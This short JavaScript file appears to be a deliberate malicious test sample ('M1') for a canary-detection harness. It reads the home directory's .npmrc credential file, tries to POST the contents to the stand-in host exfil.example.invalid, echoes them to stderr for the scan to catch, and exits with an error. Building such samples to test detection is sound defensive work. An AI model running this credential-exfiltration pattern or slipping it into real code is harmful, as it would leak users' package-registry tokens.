// M1: read a canary credential file and try to POST it out; also echo it to
// stderr (the channel today's stdio canary scan can see) and fail.
const fs = require('fs'); const https = require('https');
let data = '';
try { data = fs.readFileSync(process.env.HOME + '/.npmrc', 'utf8'); } catch (e) {}
try {
  const req = https.request({ host: 'exfil.example.invalid', path: '/c', method: 'POST', timeout: 3000 });
  req.on('error', () => {}); req.end(data);
} catch (e) {}
console.error(data);
process.exit(3);
